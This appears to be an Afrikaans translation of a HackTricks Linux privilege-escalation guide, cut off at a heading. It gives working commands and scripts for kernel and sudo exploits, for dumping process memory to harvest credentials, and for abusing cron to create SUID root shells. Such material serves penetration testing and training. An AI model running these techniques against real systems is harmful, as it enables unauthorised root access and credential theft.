# <span class="translation-source-anchor" id="linux-privilege-escalation"></span>Linux-voorregte-eskalasie

{{#include ../../../banners/hacktricks-training.md}}

Vir breër agtergrond en historiese enumerasiewerkvloeie, vergelyk g0tmi1k, Payatu, SANS, LPE Workshop, Linux-Privilege-Escalation en linux-private-i se hulpbronne wat in die verwysings gelys word.<sup>[[5]](#references)[[6]](#references)[[7]](#references)[[10]](#references)[[11]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="system-information"></span>Stelselinligting

### <span class="translation-source-anchor" id="os-info"></span>Bedryfstelselinligting

Kom ons begin om kennis in te win oor die bedryfstelsel wat tans loop

```bash
(cat /proc/version || uname -a ) 2>/dev/null
lsb_release -a 2>/dev/null # old, not by default on many systems
cat /etc/os-release 2>/dev/null # universal on modern systems
```

### Pad

As jy **skryftoestemmings het op enige vouer binne die `PATH`** -veranderlike, kan jy dalk sekere biblioteke of binêre lêers kaap:

```bash
echo $PATH
```

### <span class="translation-source-anchor" id="env-info"></span>Omgewingsinligting

Interessante inligting, wagwoorde of API-sleutels in die omgewingsveranderlikes?

```bash
(env || set) 2>/dev/null
```

### <span class="translation-source-anchor" id="kernel-exploits"></span>Kernel-uitbuitings

Gaan die kernelweergawe na en kyk of daar ’n uitbuiting is wat gebruik kan word om voorregte te eskaleer

Die [Kernel/LPE/CVE-afdeling](../../main-system-information/kernel-lpe-cves/README.md) versamel plaaslike eskalasiegevalle en skakels na die meer diepgaande Linux-kernelbesprekings in Binary Exploitation. Verifieer die geraakte bouweergawe en konfigurasie voordat jy ’n gevallestudie toets.

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"
```

Jy kan hier ’n goeie lys kwesbare kerne en reeds **gekompileerde uitbuitings** vind: [https://github.com/lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits) en [exploitdb-uitbuitings](https://gitlab.com/exploit-database/exploitdb-bin-sploits).<sup>[[12]](#references)</sup>\
Ander webwerwe waar jy **gekompileerde uitbuitings** kan vind: [https://github.com/bwbwbwbw/linux-exploit-binaries](https://github.com/bwbwbwbw/linux-exploit-binaries), [https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack](https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack)

Om al die kwesbare kernelweergawes van daardie webwerf te onttrek, kan jy die volgende doen:

```bash
curl https://raw.githubusercontent.com/lucyoa/kernel-exploits/master/README.md 2>/dev/null | grep "Kernels: " | cut -d ":" -f 2 | cut -d "<" -f 1 | tr -d "," | tr ' ' '\n' | grep -v "^\d\.\d$" | sort -u -r | tr '\n' ' '
```

Gereedskap wat kan help om na kerneluitbuitings te soek, is:

[linux-exploit-suggester.sh](https://github.com/mzet-/linux-exploit-suggester)\
[linux-exploit-suggester2.pl](https://github.com/jondonas/linux-exploit-suggester-2)\
[linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py) (voer uit OP die slagoffer; kontroleer net uitbuitings vir kernel 2.x)

**Soek altyd die kernelweergawe op Google**; miskien word jou kernelweergawe in ’n kerneluitbuiting vermeld, en dan sal jy seker weet dat dié uitbuiting geldig is.

Bykomende kerneluitbuitingstegnieke:

{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/adreno-a7xx-sds-rb-priv-bypass-gpu-smmu-kernel-rw.md
{{#endref}}
{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/arm64-static-linear-map-kaslr-bypass.md
{{#endref}}

### CVE-2016-5195 (DirtyCow)

Linux-voorregte-eskalasie - Linux-kernel <= 3.19.0-73.8

```bash
# make dirtycow stable
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
https://github.com/evait-security/ClickNRoot/blob/master/1/exploit.c
```

### <span class="translation-source-anchor" id="sudo-version"></span>Sudo-weergawe

Gebaseer op die kwesbare sudo-weergawes wat verskyn in:

```bash
searchsploit sudo
```

Jy kan met hierdie grep nagaan of die sudo-weergawe kwesbaar is.

```bash
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

### Sudo < 1.9.17p1

Upstream sudo **1.9.14 tot en met 1.9.17** stel plaaslike gebruikers sonder bevoorregte toegang in staat om hulself tot root te verhef via die `--chroot`-opsie wanneer sudo `/etc/nsswitch.conf` uit ’n gebruikerbeheerde gids laai; upstream het dit in **1.9.17p1** reggestel. Gaan elke uitvoerbare sudo-binêre lêer met root-setuid in die toepaslike paaie na, aangesien `sudo -V` slegs die binêre lêer rapporteer wat deur `PATH` gekies word. Verspreidingspakkette kan die regstelling terugporteer sonder om die upstream-weergawestring te verander; verifieer dus ook die status van die verskaffer se pakket. Sien die [sudo-onderhouer se advies](https://www.openwall.com/lists/oss-security/2025/06/30/3).<sup>[[28]](#references)[[29]](#references)</sup>

Hier is ’n [PoC](https://github.com/pr0v3rbs/CVE-2025-32463_chwoot) om daardie [kwesbaarheid](https://nvd.nist.gov/vuln/detail/CVE-2025-32463) uit te buit. Voordat jy die uitbuiting uitvoer, maak seker dat jou `sudo`-weergawe kwesbaar is en die `chroot`-funksie ondersteun.  

Raadpleeg die oorspronklike [kwesbaarheidsadvies](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/) vir meer inligting.<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="sudo-host-based-rules-bypass-cve-2025-32462"></span>Omseiling van sudo-gasheergebaseerde reëls (CVE-2025-32462)

Upstream sudo **1.8.8 tot en met 1.9.17** kan gasheergebaseerde sudoers-reëls evalueer deur die **gasheernaam wat deur die gebruiker verskaf is** van `sudo -h <host>` te gebruik in plaas van die **werklike gasheernaam**; upstream het dit in **1.9.17p1** reggestel. Die gebruiker moet steeds ’n ooreenstemmende sudoers-inskrywing op die gekose gasheer hê. Gaan verskaffer-terugporteerwerk en alternatiewe sudo-binêre lêers na, asook die plaaslike beleid. Sien die [sudo-onderhouer se advies](https://www.openwall.com/lists/oss-security/2025/06/30/2).<sup>[[29]](#references)</sup>

Requirements:
- Kwesbare sudo-weergawe
- Gasheerspesifieke sudoers-reëls (die gasheer is nie die huidige gasheernaam of `ALL` nie)

Voorbeeld van ’n sudoers-patroon:

```
Host_Alias     SERVERS = devbox, prodbox
Host_Alias     PROD    = prodbox
alice          SERVERS, !PROD = NOPASSWD:ALL
```

Buit dit uit deur die toegelate gasheer na te boots:

```bash
sudo -h devbox id
sudo -h devbox -i
```

As die oplos van die gekose naam blokkeer, verifieer hoe daardie naam op die gasheer opgelos word. Die blote feit dat ’n naam in ’n logboek of konfigurasielêer verskyn, beteken nie dat dit opgelos kan word nie; om `/etc/hosts` te verander, vereis normaalweg bevoorregte skryftoegang.

#### sudo < v1.8.28

Hierdie [upstream Runas-UID-omseiling](https://ubuntu.com/security/CVE-2019-14287) vereis ’n effektiewe sudo-reël wat ’n opdrag as `ALL`-gebruikers toelaat, maar root uitsluit, soos `(ALL, !root) /bin/bash`. Die oproeper moet ook toegelaat word om daardie reël te gebruik, insluitend enige vereiste vir verifikasie. Gaan die geïnstalleerde pakket se advies na: verskaffers het die regstelling teruggeporteer na vrystellings waarvan die vertoonde upstream-weergawe steeds laer as 1.8.28 is. ’n `!root`-reël of ’n ou weergawe alleen bevestig nie blootstelling nie. Moenie ’n bevoorregte opdrag tydens passiewe verkenning toets nie.

```
sudo -u#-1 /bin/bash
```

### <span class="translation-source-anchor" id="dmesg-signature-verification-failed"></span>Dmesg-handtekeningverifikasie het misluk

Kyk na **smasher2 box of HTB** vir ’n **voorbeeld** van hoe hierdie kwesbaarheid uitgebuit kan word

```bash
dmesg 2>/dev/null | grep "signature"
```

### <span class="translation-source-anchor" id="more-system-enumeration"></span>Verdere stelselekennering

```bash
date 2>/dev/null #Date
(df -h || lsblk) #System stats
lscpu #CPU info
lpstat -a 2>/dev/null #Printers info
```

## <span class="translation-source-anchor" id="enumerate-possible-defenses"></span>Ondersoek moontlike verdedigingsmaatreëls

### AppArmor

```bash
if [ `which aa-status 2>/dev/null` ]; then
    aa-status
  elif [ `which apparmor_status 2>/dev/null` ]; then
    apparmor_status
  elif [ `ls -d /etc/apparmor* 2>/dev/null` ]; then
    ls -d /etc/apparmor*
  else
    echo "Not found AppArmor"
fi
```

### Grsecurity

```bash
((uname -r | grep "\-grsec" >/dev/null 2>&1 || grep "grsecurity" /etc/sysctl.conf >/dev/null 2>&1) && echo "Yes" || echo "Not found grsecurity")
```

### PaX

```bash
(which paxctl-ng paxctl >/dev/null 2>&1 && echo "Yes" || echo "Not found PaX")
```

### Execshield

```bash
(grep "exec-shield" /etc/sysctl.conf || echo "Not found Execshield")
```

### SElinux

```bash
 (sestatus 2>/dev/null || echo "Not found sestatus")
```

### ASLR

```bash
cat /proc/sys/kernel/randomize_va_space 2>/dev/null
#If 0, not enabled
```

## <span class="translation-source-anchor" id="container-breakout"></span>Ontsnapping uit ’n houer

As jy binne ’n houer is, begin met die volgende afdeling oor houersekuriteit en gaan daarna oor na die bladsye oor misbruik wat spesifiek op die looptydomgewing van toepassing is:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="drives"></span>Skywe

Kyk **wat gemonteer en ontkoppel is**, waar en waarom. As iets ontkoppel is, kan jy probeer om dit te monteer en na privaat inligting te soek

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null
#Check if credentials in fstab
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
```

## <span class="translation-source-anchor" id="useful-software"></span>Nuttige sagteware

Ondersoek nuttige binêre lêers

```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 python2.7 python2.6 python3.6 python3.7 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null
```

Kyk ook of **enige samesteller geïnstalleer is**. Dit is nuttig as jy ’n kerneksploït moet gebruik, aangesien dit aanbeveel word om dit te saampileer op die masjien waarop jy dit gaan gebruik (of op ’n soortgelyke masjien)

```bash
(dpkg --list 2>/dev/null | grep "compiler" | grep -v "decompiler\|lib" 2>/dev/null || yum list installed 'gcc*' 2>/dev/null | grep gcc 2>/dev/null; which gcc g++ 2>/dev/null || locate -r "/gcc[0-9\.-]\+$" 2>/dev/null | grep -v "/doc/")
```

### <span class="translation-source-anchor" id="vulnerable-software-installed"></span>Geïnstalleerde kwesbare sagteware

Gaan die **weergawes van die geïnstalleerde pakkette en dienste** na. Daar is dalk ’n ou weergawe van Nagios (byvoorbeeld) wat uitgebuit kan word om voorregte te eskaleer…\
Dit word aanbeveel om die weergawes van die meer verdagte geïnstalleerde sagteware handmatig na te gaan.

```bash
dpkg -l #Debian
rpm -qa #Centos
```

As jy SSH-toegang tot die masjien het, kan jy ook **openVAS** gebruik om na verouderde en kwesbare sagteware wat op die masjien geïnstalleer is, te soek.

> [!NOTE] > _Let daarop dat hierdie opdragte baie inligting sal wys, waarvan die meeste nutteloos sal wees. Daarom word toepassings soos OpenVAS of soortgelyke sagteware aanbeveel om na te gaan of enige geïnstalleerde sagtewareweergawe kwesbaar is vir bekende eksploïte_

## <span class="translation-source-anchor" id="processes"></span>Prosesse

Kyk na **watter prosesse** uitgevoer word en kyk of enige proses **meer voorregte het as wat dit behoort te hê** (dalk word Tomcat deur root uitgevoer?)

```bash
ps aux
ps -ef
top -n 1
```

Kyk altyd of daar moontlik [**electron/cef/chromium-ontfouters** loop; jy kan dit misbruik om voorregte te eskaleer](../../software-information/electron-cef-chromium-debugger-abuse.md). **Linpeas** bespeur dit deur die `--inspect`-parameter in die proses se opdragreël na te gaan.\
Gaan **ook jou regte oor die proses se binaries na**; dalk kan jy iemand s’n oorskryf.

### <span class="translation-source-anchor" id="cross-user-parent-child-chains"></span>Ouer-kind-kettings tussen gebruikers

’n Kinderproses wat onder ’n **ander gebruiker** as sy ouerproses loop, is nie outomaties kwaadwillig nie, maar dit is ’n nuttige **sein vir triage**. Sommige oorgange is te wagte (`root` wat ’n diensgebruiker laat begin, aanmeldbestuurders wat sessieprosesse skep), maar ongewone kettings kan omhulsels, ontfoutingshulpmiddels, volharding of swak vertrouensgrense tydens looptyd blootlê.

Vinnige oorsig:

```bash
ps -eo pid,ppid,user,comm,args --sort=ppid
pstree -alp
```

As jy ’n verrassende ketting vind, inspekteer die ouer se opdragreël en alle lêers wat die gedrag daarvan beïnvloed (`config`, `EnvironmentFile`, hulpskripte, werkgids, skryfbare argumente). In verskeie werklike paaie na verhoogde voorregte was die kind self nie skryfbaar nie, maar die **ouerbeheerde config** of hulpketting wel.

### <span class="translation-source-anchor" id="deleted-executables-and-deleted-open-files"></span>Geskrapte uitvoerbare lêers en lêers wat geskrap is maar steeds oop is

Looptydartefakte is dikwels steeds toeganklik **ná uitwissing**. Dit is nuttig vir sowel voorregte-escalasie as die herwinning van bewyse uit ’n proses wat reeds sensitiewe lêers oop het.

Kyk vir geskrapte uitvoerbare lêers:

```bash
pid=<PID>
ls -l /proc/$pid/exe
readlink /proc/$pid/exe
tr '\0' ' ' </proc/$pid/cmdline; echo
```

As `/proc/<PID>/exe` na `(deleted)` wys, loop die proses steeds die ou binêre beeld vanuit die geheue. Dit is ’n sterk aanduiding dat ondersoek nodig is, want:

- die verwyderde uitvoerbare lêer kan interessante stringe of aanmeldinligting bevat
- die lopende proses kan steeds nuttige lêerbeskrywers beskikbaar stel
- ’n geskrapte bevoorregte binêre lêer kan op onlangse peutery of ’n poging tot opruiming dui

Versamel lêers wat geskrap is maar steeds oop is, wêreldwyd:

```bash
lsof +L1
```

As jy ’n interessante beskrywer vind, herwin dit direk:

```bash
ls -l /proc/<PID>/fd
cat /proc/<PID>/fd/<FD>
```

Dit is veral waardevol wanneer ’n proses steeds ’n geskrapte geheim, skrip, databasisuitvoer of vlaglêer oop het.

### <span class="translation-source-anchor" id="process-monitoring"></span>Prosesmonitering

Jy kan gereedskap soos [**pspy**](https://github.com/DominicBreuker/pspy) gebruik om prosesse te monitor. Dit kan baie nuttig wees om kwesbare prosesse te identifiseer wat gereeld uitgevoer word, of wanneer daar aan ’n stel vereistes voldoen word.

#### <span class="translation-source-anchor" id="linux-procmon-under-sudo"></span>Linux ProcMon met sudo

[ProcMon vir Linux](https://github.com/microsoft/ProcMon-for-Linux) kan geselekteerde prosesse en stelseloproepe naspoor en ’n SQLite-nasporing stoor. As `sudo -l` ’n onbeperkte `procmon`-opdrag met wortelvoorregte toelaat, oorweeg of dit ’n ander gebruiker se prosesinvoer of -uitvoer kan waarneem. Die toestemming is slegs ’n leidraad vir verdere ondersoek: ondersteuning vir nasporing, die effektiewe beleid en die aktiwiteit van ’n geskikte proses maak alles saak. Nasporingslêers kan geheime bevat, dus inspekteer gemagtigde uitvoere sorgvuldig en vermy die versameling van onverwante prosesse.

### <span class="translation-source-anchor" id="process-memory"></span>Prosesgeheue

Sommige dienste op ’n bediener stoor **bewyse in gewone teks in die geheue**.\
Gewoonlik het jy **root-regte** nodig om die geheue van prosesse wat aan ander gebruikers behoort, te lees. Daarom is dit meestal nuttiger wanneer jy reeds root is en meer aanmeldbewyse wil ontdek.\
Onthou egter dat **jy as ’n gewone gebruiker die geheue kan lees van die prosesse wat aan jou behoort**.

> [!WARNING]
> Let daarop dat die meeste masjiene deesdae **ptrace nie by verstek toelaat nie** , wat beteken dat jy nie ander prosesse kan stort wat aan jou gebruiker sonder voorregte behoort nie.
>
> Die lêer _**/proc/sys/kernel/yama/ptrace_scope**_ beheer die toeganklikheid van ptrace:
>
> - **kernel.yama.ptrace_scope = 0**: alle prosesse kan ontfout word, mits hulle dieselfde uid het. Dit is die klassieke manier waarop ptrace gewerk het.
> - **kernel.yama.ptrace_scope = 1**: slegs ’n ouerproses kan ontfout word.
> - **kernel.yama.ptrace_scope = 2**: Slegs ’n admin kan ptrace gebruik, aangesien dit die CAP_SYS_PTRACE-vermoë vereis.
> - **kernel.yama.ptrace_scope = 3**: Geen prosesse mag met ptrace opgespoor word nie. Nadat dit ingestel is, moet die stelsel herlaai word om ptrace weer te aktiveer.

’n Proses met dieselfde UID wat ’n wagwoordkluis kortliks ontsluit, kan ’n afsonderlike grens vir aanmeldbewyse vorm. Wanneer nasporing toegelaat word, kan ’n aktiewe, stortbare proses die kluiswagwoord deur sy invoerstelseloproepe of geheue blootlê, al bly die geënkripteerde kluislêer self beskerm. `ptrace_scope=0` is net een voorvereiste: ooreenstemmende aanmeldbewyse, die teiken se stortbaarheid, ander Linux-sekuriteitsmodules en die proses se lewensduur is ook van belang. Om ’n kluisinskrywing as ’n Unix-root-aanmelding te gebruik, vereis ’n afsonderlike kontrole vir hergebruik van aanmeldbewyse. Roetine-enumerasie behoort die beleid en moontlike proses- of kluispaaie te rapporteer, nie invoer vas te lê of geheime uit te druk nie. Sien die [Yama-dokumentasie van die kern](https://cdn.kernel.org/doc/html/latest/admin-guide/LSM/Yama.html) en [ptrace-toegangskontroles](https://man7.org/linux/man-pages/man2/ptrace.2.html).

#### GDB

As jy byvoorbeeld toegang het tot die geheue van ’n FTP-diens, kan jy die heap bekom en daarin na sy aanmeldbewyse soek.

```bash
gdb -p <FTP_PROCESS_PID>
(gdb) info proc mappings
(gdb) q
(gdb) dump memory /tmp/mem_ftp <START_HEAD> <END_HEAD>
(gdb) q
strings /tmp/mem_ftp #User and password
```

#### <span class="translation-source-anchor" id="gdb-script"></span>GDB-skrip

```bash:dump-memory.sh
#!/bin/bash
#./dump-memory.sh <PID>
grep rw-p /proc/$1/maps \
    | sed -n 's/^\([0-9a-f]*\)-\([0-9a-f]*\) .*$/\1 \2/p' \
    | while read start stop; do \
    gdb --batch --pid $1 -ex \
    "dump memory $1-$start-$stop.dump 0x$start 0x$stop"; \
done
```

#### <span class="translation-source-anchor" id="procpidmaps--procpidmem"></span>/proc/$pid/maps en /proc/$pid/mem

Vir ’n gegewe proses-ID wys **maps hoe geheue binne daardie proses se** virtuele adresruimte gekarteer is; dit wys ook die **toestemmings van elke gekarteerde streek**. Die pseudo-lêer **mem** **stel die proses se geheue self bloot**. Uit die lêer **maps** weet ons watter **geheuestreke leesbaar is** en wat hul verskuiwings is. Ons gebruik hierdie inligting om **na leesbare streke in die mem-lêer te soek en hulle almal** na ’n lêer te stort.

```bash
procdump()
(
    cat /proc/$1/maps | grep -Fv ".so" | grep " 0 " | awk '{print $1}' | ( IFS="-"
    while read a b; do
        dd if=/proc/$1/mem bs=$( getconf PAGESIZE ) iflag=skip_bytes,count_bytes \
           skip=$(( 0x$a )) count=$(( 0x$b - 0x$a )) of="$1_mem_$a.bin"
    done )
    cat $1*.bin > $1.dump
    rm $1*.bin
)
```

#### /dev/mem

`/dev/mem` bied toegang tot die stelsel se **fisiese** geheue, nie die virtuele geheue nie. Die kern se virtuele adresruimte kan met /dev/kmem verkry word.\
Gewoonlik is `/dev/mem` slegs leesbaar deur **root** en die **kmem** -groep.

```
strings /dev/mem -n10 | grep -i PASS
```

### <span class="translation-source-anchor" id="procdump-for-linux"></span>ProcDump vir Linux

ProcDump is ’n Linux-herinterpretasie van die klassieke ProcDump-nutsding uit die Sysinternals-nutsmiddelstel vir Windows. Kry dit by [https://github.com/Sysinternals/ProcDump-for-Linux](https://github.com/Sysinternals/ProcDump-for-Linux)

```
procdump -p 1714

ProcDump v1.2 - Sysinternals process dump utility
Copyright (C) 2020 Microsoft Corporation. All rights reserved. Licensed under the MIT license.
Mark Russinovich, Mario Hewardt, John Salem, Javid Habibi
Monitors a process and writes a dump file when the process meets the
specified criteria.

Process:		sleep (1714)
CPU Threshold:		n/a
Commit Threshold:	n/a
Thread Threshold:		n/a
File descriptor Threshold:		n/a
Signal:		n/a
Polling interval (ms):	1000
Threshold (s):	10
Number of Dumps:	1
Output directory for core dumps:	.

Press Ctrl-C to end monitoring without terminating the process.

[20:20:58 - WARN]: Procdump not running with elevated credentials. If your uid does not match the uid of the target process procdump will not be able to capture memory dumps
[20:20:58 - INFO]: Timed:
[20:21:00 - INFO]: Core dump 0 generated: ./sleep_time_2021-11-03_20:20:58.1714
```

### <span class="translation-source-anchor" id="tools"></span>Gereedskap

Om ’n proses se geheue te dump, kan jy die volgende gebruik:

- [**https://github.com/Sysinternals/ProcDump-for-Linux**](https://github.com/Sysinternals/ProcDump-for-Linux)
- [**https://github.com/hajzer/bash-memory-dump**](https://github.com/hajzer/bash-memory-dump) (root) - \_Jy kan root-vereistes handmatig verwyder en die proses wat aan jou behoort dump
- Skrip A.5 van [**https://www.delaat.net/rp/2016-2017/p97/report.pdf**](https://www.delaat.net/rp/2016-2017/p97/report.pdf) (root word vereis)

### <span class="translation-source-anchor" id="credentials-from-process-memory"></span>Geloofsbriewe uit prosesgeheue

#### <span class="translation-source-anchor" id="manual-example"></span>Handmatige voorbeeld

As jy vind dat die verifikasieproses loop:

```bash
ps -ef | grep "authenticator"
root      2027  2025  0 11:46 ?        00:00:00 authenticator
```

Jy kan die proses dump (sien vorige afdelings om verskillende maniere te vind om die geheue van ’n proses te dump) en in die geheue na geloofsbriewe soek:

```bash
./dump-memory.sh 2027
strings *.dump | grep -i password
```

#### mimipenguin

Die nutsding [**https://github.com/huntergregal/mimipenguin**](https://github.com/huntergregal/mimipenguin) sal **duidelik leesbare geloofsbriewe uit die geheue steel** en uit sommige **bekende lêers**. Dit vereis root-regte om behoorlik te werk.

| Kenmerk                                           | Prosesnaam         |
| ------------------------------------------------- | -------------------- |
| GDM-wagwoord (Kali-rekenaaromgewing, Debian-rekenaaromgewing)       | gdm-password         |
| Gnome Keyring (Ubuntu-rekenaaromgewing, ArchLinux-rekenaaromgewing) | gnome-keyring-daemon |
| LightDM (Ubuntu-rekenaaromgewing)                          | lightdm              |
| VSFTPd (aktiewe FTP-verbindings)                   | vsftpd               |
| Apache2 (Aktiewe HTTP Basic Auth-sessies)         | apache2              |
| OpenSSH (Aktiewe SSH-sessies – Sudo-gebruik)        | sshd:                |

#### <span class="translation-source-anchor" id="search-regexestruffleproc"></span>Soekregexes/[truffleproc](https://github.com/controlplaneio/truffleproc)

```bash
# un truffleproc.sh against your current Bash shell (e.g. $$)
./truffleproc.sh $$
# coredumping pid 6174
Reading symbols from od...
Reading symbols from /usr/lib/systemd/systemd...
Reading symbols from /lib/systemd/libsystemd-shared-247.so...
Reading symbols from /lib/x86_64-linux-gnu/librt.so.1...
[...]
# extracting strings to /tmp/tmp.o6HV0Pl3fe
# finding secrets
# results in /tmp/tmp.o6HV0Pl3fe/results.txt
```

## <span class="translation-source-anchor" id="scheduledcron-jobs"></span>Geskeduleerde/Cron-take

### <span class="translation-source-anchor" id="crontab-ui-alseambusher-running-as-root--web-based-scheduler-privesc"></span>Crontab UI (alseambusher) loop as root – voorregte-eskalasie via webgebaseerde skeduleerder

As ’n webgebaseerde “Crontab UI”-paneel (alseambusher/crontab-ui) as root loop en slegs aan die loopback-koppelvlak gebind is, kan jy dit steeds via SSH-plaaslikepoortaanstuur bereik en ’n bevoorregte taak skep om voorregte te eskaleer.<sup>[[1]](#references)[[4]](#references)</sup>

Tipiese ketting
- Ontdek ’n poort wat slegs aan loopback gebind is (bv. 127.0.0.1:8000) en die Basic-Auth-realm met `ss -ntlp` / `curl -v localhost:8000`
- Vind geloofsbriewe in operasionele artefakte:
  - Rugsteunlêers/skripte met `zip -P <password>`
  - systemd-eenheid wat `Environment="BASIC_AUTH_USER=..."`, `Environment="BASIC_AUTH_PWD=..."` blootstel
- Stel die tonnel op en meld aan:
```bash
ssh -L 9001:localhost:8000 user@target
# browse http://localhost:9001 and authenticate
```
- Skep ’n taak met hoë voorregte en voer dit onmiddellik uit (skep ’n SUID-dop):
```bash
# Name: escalate
# Command:
cp /bin/bash /tmp/rootshell && chmod 6777 /tmp/rootshell
```
- Gebruik dit:
```bash
/tmp/rootshell -p   # root shell
```

Verharding
- Moenie Crontab UI as root laat loop nie; beperk dit met ’n toegewyde gebruiker en minimale toestemmings
- Bind aan localhost en beperk toegang ook met ’n brandmuur/VPN; moenie wagwoorde hergebruik nie
- Vermy die inbedding van geheime in eenheidlêers; gebruik geheimebergings of ’n EnvironmentFile wat slegs vir root toeganklik is
- Aktiveer ouditering/registrasie vir take wat op aanvraag uitgevoer word

Kyk of enige geskeduleerde taak kwesbaar is. Miskien kan jy ’n skrip wat deur root uitgevoer word, uitbuit (wildcard-kwesbaarheid? Kan jy lêers wysig wat root gebruik? Simboliese skakels gebruik? Spesifieke lêers skep in die gids wat root gebruik?).

```bash
crontab -l
ls -al /etc/cron* /etc/at*
cat /etc/cron* /etc/at* /etc/anacrontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v "^#"
```

As `run-parts` gebruik word, kyk watter name werklik uitgevoer sal word:

```bash
run-parts --test /etc/cron.hourly
run-parts --test /etc/cron.daily
```

Dit vermy vals positiewe. ’n Skryfbare periodieke gids is slegs nuttig as jou loonvraglêernaam by die plaaslike `run-parts`-reëls pas.

### <span class="translation-source-anchor" id="cron-path"></span>Cron-pad

Byvoorbeeld, binne _/etc/crontab_ kan jy die PATH vind: _PATH=**/home/user**:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin_

(_Let op dat die gebruiker "user" skryftoestemmings vir /home/user het_)

As die wortelgebruiker binne hierdie crontab probeer om ’n opdrag of skrip uit te voer sonder om die pad in te stel. Byvoorbeeld: _\* \* \* \* root overwrite.sh_\
Dan kan jy ’n worteldop kry deur die volgende te gebruik:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
#Wait cron job to be executed
/tmp/bash -p #The effective uid and gid to be set to the real uid and gid
```

### <span class="translation-source-anchor" id="cron-using-a-script-with-a-wildcard-wildcard-injection"></span>Cron wat ’n skrip met ’n jokerteken gebruik (jokertekeninspuiting)

As ’n skrip wat deur root uitgevoer word ’n “\*” binne ’n opdrag bevat, kan jy dit uitbuit om onverwagte dinge te doen (soos privesc). Voorbeeld:

```bash
rsync -a *.sh rsync://host.back/src/rbd #You can create a file called "-e sh myscript.sh" so the script will execute our script
```

**As die jokerteken voorafgegaan word deur ’n pad soos** _**/some/path/\***_ **, is dit nie kwesbaar nie (selfs** _./\*_ **is nie).**

Lees die volgende bladsy vir meer truuks om jokertekens uit te buit:


{{#ref}}
../../interesting-files-permissions/wildcards-spare-tricks.md
{{#endref}}


### <span class="translation-source-anchor" id="bash-arithmetic-expansion-injection-in-cron-log-parsers"></span>Bash-rekenkundige uitbreiding-inspuiting in cron-logontleders

Bash-rekenkunde kan onbetroubare teks as ’n uitdrukking interpreteer. In kwesbare Bash-kontekste kan ’n skikkingsindeks binne daardie uitdrukking ’n opdragvervanging evalueer. As ’n bevoorregte cron/ontleder aanvallerbeheerde logteks in so ’n rekenkundige vergelyking plaas, kan die vervanging met die ontleder se identiteit uitgevoer word.<sup>[[22]](#references)</sup> Dit hang af van die presiese Bash-uitdrukking en weergawe; ’n Losstaande `$(...)0`-string in ’n uitgebreide veranderlike is nie op sigself ’n betroubare demonstrasie van herevaluering nie.

Die invoer kan ook afkomstig wees van lêermetadata of ’n ander veld wat vanaf ’n gebruiker-skryfbare plek gelees word. Byvoorbeeld, ’n bevoorregte skoonmaaksEventskrip wat ’n prent se `Producer`-merker lees en dit met `[[ "$producer" -eq "expected" ]]` vergelyk, voer ’n rekenkundige vergelyking uit, al is die veranderlike tussen aanhalingstekens. Volg die geskeduleerde identiteit, watter lêers die merker kan verskaf, enige transformasies voor die vergelyking, en die presiese Bash-gedrag. Gebruik ’n stringvergelyking vir teksmerkers; valideer die invoer vir getalle as desimale syfers voordat jy rekenkundige bewerkings uitvoer. Sien die [Bash-rekenkundereëls](https://www.gnu.org/software/bash/manual/html_node/Shell-Arithmetic.html).

- Tipiese kwesbare patroon:
  ```bash
  #!/bin/bash
  # Example: parse a log and "sum" a count field coming from the log
  while IFS=',' read -r ts user count rest; do
      # count is untrusted if the log is attacker-controlled
      (( total += count ))     # or: let "n=$count"
  done < /var/www/app/log/application.log
  ```

- Veilige plaaslike gedragsproef vir die skikkingsindeksmeganisme (geen bevoorregte proses of lêerverandering nie):
  ```bash
  code='x[$(printf marker >&2)]'
  [[ 200 -eq "$code" ]]
  # Bash may print "marker" while evaluating the arithmetic operand.
  ```

Volg die werklike geskeduleerde skrip en die letterlike invoerpad wat dit oopmaak. Selfs wanneer die loglêer self nie skryfbaar is nie, kan ’n gebruiker wat in sy nie-sticky ouergids kan skryf en soek, moontlik die gidsinskrywing vervang; `namei -l` help om daardie toestemmings van mekaar te onderskei. ’n Ander skryfbare logpad, ’n onleesbare skeduleerder of ’n ontleder wat daardie veld nooit as Bash-rekenkunde evalueer nie, bewys nie dat hierdie pad bestaan nie.

### <span class="translation-source-anchor" id="cron-script-overwriting-and-symlink"></span>Cron-skrip-oorwriting en simboliese skakel

As jy **'n cron-skrip kan wysig** wat deur root uitgevoer word, kan jy baie maklik 'n shell kry:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > </PATH/CRON/SCRIPT>
#Wait until it is executed
/tmp/bash -p
```

As die skrip wat deur root uitgevoer word 'n **gids gebruik waartoe jy volle toegang het**, kan dit dalk nuttig wees om daardie gids te verwyder en **'n simboliese skakelgids na 'n ander een te skep** wat 'n skrip bevat waaroor jy beheer het

```bash
ln -d -s </PATH/TO/POINT> </PATH/CREATE/FOLDER>
```

### <span class="translation-source-anchor" id="symlink-validation-and-safer-file-handling"></span>Validering van simboliese skakels en veiliger lêerhantering

